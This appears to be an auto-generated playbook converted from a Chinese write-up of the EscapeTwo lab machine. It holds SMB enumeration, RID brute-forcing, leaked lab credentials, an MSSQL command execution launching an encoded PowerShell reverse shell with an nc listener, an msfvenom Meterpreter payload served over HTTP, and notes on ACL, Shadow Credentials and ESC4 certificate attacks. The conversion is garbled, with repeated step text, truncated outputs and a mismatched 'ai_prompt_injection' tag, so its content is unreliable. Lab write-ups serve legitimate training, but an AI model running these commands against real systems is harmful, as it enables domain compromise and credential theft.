---
id: challenge-escapetwo-7248ea
name: EscapeTwo
description: 在扫描结果中得到两个主机名，将其添加到 /etc/hosts DC01.sequel.htb sequel.htb
category: misc
triggers: [escapetwo, ai_prompt_injection, ctf 11]
tools: [nmap, netcat, python, file, smbclient, evil-winrm]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-0373f3d811f3
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec, impacket, bloodhound]
---
# EscapeTwo

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-0373f3d811f3.json` (`TECH-F5B23F1EDB9C63ED`)
**Source validation:** `imported`

## When to use

- EscapeTwo
- ai_prompt_injection
- CTF 11

## Steps

### 1. 信息搜集

在扫描结果中得到两个主机名，将其添加到 /etc/hosts DC01.sequel.htb sequel.htb

**Expected:** ┌──(randark ㉿ kali)-[~] └─$ sudo ./tools/fscan-1.8.4/fscan -h {target_ip} start infoscan {target_ip}:135 open {target_ip}:445 open {target_ip}:139 open {target_ip}:1433 open {target_ip}:88 open [*] alive ports len is: 5 start vulscan [*] NetInfo [*]{target_ip} [->]DC01 [->]{target_ip} 已完成 5/5 [*] 扫描结束, 耗时: 58.843735496s ┌──(randark ㉿ kali)-[~] └─$ sudo nmap -v --min-rate=2000 -A -p- {target_ip} Nmap scan report for bogon ({target_ip}) Host is up (0.11s latency). Not shown: 65509 filtered tcp por

### 2. Windows SMB 探测

尝试列出共享目录 看一下 Accounting Department 这个共享有什么东西 将两个 xlsx 表格文件下载下来查看 但是出于未知原因，下载得到的 xlsx 文件存在有数据块错误 手动进行修复之后，在 accounts.xlsx 文件中得到以下凭据

```bash
┌──(randark ㉿ kali)-[~]
└─$ crackmapexec smb sequel.htb -u "rose" -p "KxEPkKe6R8su" --rid-brute
SMB         sequel.htb      445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:sequel.htb) (signing:True) (SMBv1:False)
SMB         sequel.htb      445    DC01             [+] sequel.htb\rose:KxEPkKe6R8su
SMB         sequel.htb      445    DC01             [+] Brute forcing RIDs
SMB         sequel.htb      445    DC01             498: SEQUEL\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         sequel.htb      445    DC01             500: SEQUEL\Administrator (SidTypeUser)
SMB         sequel.htb      445    DC01             501: SEQUEL\Guest (SidTypeUser)
SMB         sequel.htb      445    DC01             502: SEQUEL\krbtgt (SidTypeUser)
SMB         sequel.htb      445    DC01             512: SEQUEL\Domain Admins (SidTypeGroup)
SMB         sequel.htb      445    DC01             513: SEQUEL\Domain Users (SidTypeGroup)
SMB         sequel.htb      445    DC01             514: SEQUEL\Domain Guests (SidTypeGroup)
SMB         sequel.htb      445    DC01             515: SEQUEL\Domain Computers (SidTypeGroup)
SMB         sequel.htb      445    DC01             516: SEQUEL\Domain Controllers (SidTypeGroup)
SMB         sequel.htb      445    DC01             517: SEQUEL\Cert Publishers (SidTypeAlias)
SMB         sequel.htb      445    DC01             518: SEQUEL\Schema Admins (SidTypeGroup)
SMB         sequel.htb      445    DC01             519: SEQUEL\Enterprise Admins (SidTypeGroup)
SMB         sequel.htb      445    DC01             520: SEQUEL\Group Policy Creator Owners (SidTypeGroup)
SMB         sequel.htb      445    DC01             521: SEQUEL\Read-only Domain Controllers (SidTypeGroup)
SMB         sequel.htb      445    DC01             522: SEQUEL\Cloneable Domain Controllers (SidTypeGroup)
SMB         sequel.htb      445    DC01             525: SEQUEL\Protected Users (SidTypeGroup)
SMB         sequel.htb      445    DC01             526: SEQUEL\Key Admins (SidTypeGroup)
SMB         sequel.htb      445    DC01             527: SEQUEL\Enterprise Key Admins (SidTypeGroup)
SMB         sequel.htb      445    DC01             553: SEQUEL\RAS and IAS Servers (SidTypeAlias)
SMB         sequel.htb      445    DC01             571: SEQUEL\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         sequel.htb      445    DC01             572: SEQUEL\Denied RODC Password Replication Group (SidTypeAlias)
SMB         sequel.htb      445    DC01             1000: SEQUEL\DC01$ (SidTypeUser)
SMB         sequel.htb      445    DC01             1101: SEQUEL\DnsAdmins (SidTypeAlias)
SMB         sequel.htb      445    DC01             1102: SEQUEL\DnsUpdateProxy (SidTypeGroup)
SMB         sequel.htb      445    DC01             1103: SEQUEL\michael (SidTypeUser)
SMB         sequel.htb      445    DC01             1114: SEQUEL\ryan (SidTypeUser)
SMB         sequel.htb      445    DC01             1116: SEQUE
```

### 3. Windows SMB 探测 (command 2)

尝试列出共享目录 看一下 Accounting Department 这个共享有什么东西 将两个 xlsx 表格文件下载下来查看 但是出于未知原因，下载得到的 xlsx 文件存在有数据块错误 手动进行修复之后，在 accounts.xlsx 文件中得到以下凭据

```bash
┌──(randark ㉿ kali)-[~]
└─$ smbclient -U rose -L {target_ip}
Password for [WORKGROUP\rose]:

        Sharename               Type      Comment
        ---------               ----      -------
        Accounting Department   Disk
        ADMIN$                  Disk      Remote Admin
        C$                      Disk      Default share
        IPC$                    IPC       Remote IPC
        NETLOGON                Disk      Logon server share
        SYSVOL                  Disk      Logon server share
        Users                   Disk
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to {target_ip} failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

### 4. Windows SMB 探测 (command 3)

尝试列出共享目录 看一下 Accounting Department 这个共享有什么东西 将两个 xlsx 表格文件下载下来查看 但是出于未知原因，下载得到的 xlsx 文件存在有数据块错误 手动进行修复之后，在 accounts.xlsx 文件中得到以下凭据

```bash
┌──(randark ㉿ kali)-[~]
└─$ smbclient //{target_ip}/'Accounting Department' -U rose
Password for [WORKGROUP\rose]:
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Sun Jun  9 18:52:21 2024
  ..                                  D        0  Sun Jun  9 18:52:21 2024
  accounting_2024.xlsx                A    10217  Sun Jun  9 18:14:49 2024
  accounts.xlsx                       A     6780  Sun Jun  9 18:52:07 2024

                6367231 blocks of size 4096. 928869 blocks available
```

### 5. Windows Mssql

结合扫描到的 mssql 服务，以及泄露的 sa@sequel.htb 凭据，尝试登录 mssql 服务 尝试基于 mssql 服务反弹 shell

```bash
# Session 1
┌──(randark ㉿ kali)-[~]
└─$ netexec mssql sequel.htb -u sa -p MSSQLP@ssw0rd! --local-auth -x 'powershell -e J.........pAA=='
MSSQL       {target_ip}     1433   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:sequel.htb)
MSSQL       {target_ip}     1433   DC01             [+] DC01\sa:MSSQLP@ssw0rd! (Pwn3d!)
MSSQL       {target_ip}     1433   DC01             [-] Execute command failed, error: 'NXCAdapter' object has no attribute 'merge_extra'

# Session 2
┌──(randark ㉿ kali)-[~]
└─$ nc -lvnp 9999
listening on [any] 9999 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 50242
whoami
sequel\sql_svc
PS C:\Windows\system32>
```

**Expected:** ┌──(randark ㉿ kali)-[~] └─$ netexec mssql sequel.htb -u sa -p MSSQLP@ssw0rd! [*] First time use detected [*] Creating home directory structure [*] Creating missing folder logs [*] Creating missing folder modules [*] Creating missing folder protocols [*] Creating missing folder workspaces [*] Creating missing folder obfuscated_scripts [*] Creating missing folder screenshots [*] Creating default workspace [*] Initializing WINRM protocol database [*] Initializing SMB protocol database [*] Initializ

### 6. 权限维持 sequel\sql_svc

部署载荷之后，建立监听接收 C2 会话

**Expected:** # Kali ┌──(randark ㉿ kali)-[~] └─$ msfvenom -p windows/meterpreter/reverse_tcp LHOST={target_ip} LPORT=9111 -f exe -o {target_ip}-9111.exe [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x86 from the payload No encoder specified, outputting raw payload Payload size: 354 bytes Final size of exe file: 73802 bytes Saved as: {target_ip}-9111.exe ┌──(randark ㉿ kali)-[~] └─$ sudo python3 -m http.server 80 Serving HTTP on 0.0.

### 7. 提权至 ryan

以 SEQUEL\sql_svc 用户的权限，在靶机上搜集信息，得到 [OPTIONS] ACTION="Install" QUIET="True" FEATURES=SQL INSTANCENAME="SQLEXPRESS" INSTANCEID="SQLEXPRESS" RSSVCACCOUNT="NT Service\ReportServer$SQLEXPRESS" AGTSVCACCOUNT="NT AUTHORITY\NETWORK SERVICE" AGTSVCSTARTUPTYPE="Manual" COMMFABRICPORT="0" COMMFABRICNETWORKLEVEL=""0" COMMFABRICENCRYPTION="0" MATRIXCMBRICKCOMMPORT="0" SQLSVCSTARTUPTYPE="Automatic" FILESTREAMLEVEL="0" ENABLERANU="False" SQLCOLLATION="SQL_Latin1_General_CP1_CI_AS" SQLSVCACCOUNT="SEQUEL\sql_svc Documented artifact: 然后启动 `bloodhound` 进行分析 参考 [Active Directory - Access Controls ACL/ACE - Internal All The Things](https://swisskyrepo.github.io/InternalAllTheThings/active-directory/ad-adds-acl-ace/#writedacl) 先将 ryan 设置成 owner

**Expected:** 尝试使用 `ryan:WqSZAF6CysDQbGb3` 这个凭据，通过 `evil-winrm` 进行攻击 ... ## 权限维持 sequel\ryan ... ## FLAG - USER ... ## BloodHound 枚举 ... 参考 [DACL (Discretionary Access Control List) Attack | Exploit Notes](https://exploit-notes.hdks.org/exploit/windows/active-directory/dacl-attack/#2.-read-dacl) 而后利用 dacledit 修改 ACL ... 即可尝试获取 Shadow Credentials ... 将票据保存至环境变量 ... 而后尝试枚举漏洞 ... ## Windows 域攻击 参考 ESC4 - Access Control Vulnerabilities [Active Directory - Certificate Services - Internal All The Things](https://sw

### 8. 提权至 ryan (command 2)

以 SEQUEL\sql_svc 用户的权限，在靶机上搜集信息，得到 [OPTIONS] ACTION="Install" QUIET="True" FEATURES=SQL INSTANCENAME="SQLEXPRESS" INSTANCEID="SQLEXPRESS" RSSVCACCOUNT="NT Service\ReportServer$SQLEXPRESS" AGTSVCACCOUNT="NT AUTHORITY\NETWORK SERVICE" AGTSVCSTARTUPTYPE="Manual" COMMFABRICPORT="0" COMMFABRICNETWORKLEVEL=""0" COMMFABRICENCRYPTION="0" MATRIXCMBRICKCOMMPORT="0" SQLSVCSTARTUPTYPE="Automatic" FILESTREAMLEVEL="0" ENABLERANU="False" SQLCOLLATION="SQL_Latin1_General_CP1_CI_AS" SQLSVCACCOUNT="SEQUEL\sql_svc

**Expected:** 尝试使用 `ryan:WqSZAF6CysDQbGb3` 这个凭据，通过 `evil-winrm` 进行攻击 ... ## 权限维持 sequel\ryan ... ## FLAG - USER ... ## BloodHound 枚举 ... 参考 [DACL (Discretionary Access Control List) Attack | Exploit Notes](https://exploit-notes.hdks.org/exploit/windows/active-directory/dacl-attack/#2.-read-dacl) 而后利用 dacledit 修改 ACL ... 即可尝试获取 Shadow Credentials ... 将票据保存至环境变量 ... 而后尝试枚举漏洞 ... ## Windows 域攻击 参考 ESC4 - Access Control Vulnerabilities [Active Directory - Certificate Services - Internal All The Things](https://sw

## Placeholders to review

`SMB`, `DC01`, `SEQUEL`, `RAS`, `IAS`, `RODC`, `SEQUE`, `WORKGROUP`, `ADMIN`, `IPC`, `NETLOGON`, `SYSVOL`, `SMB1`, `NT_STATUS_RESOURCE_NAME_NOT_FOUND`, `MSSQLP`, `MSSQL`, `UNKNOWN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
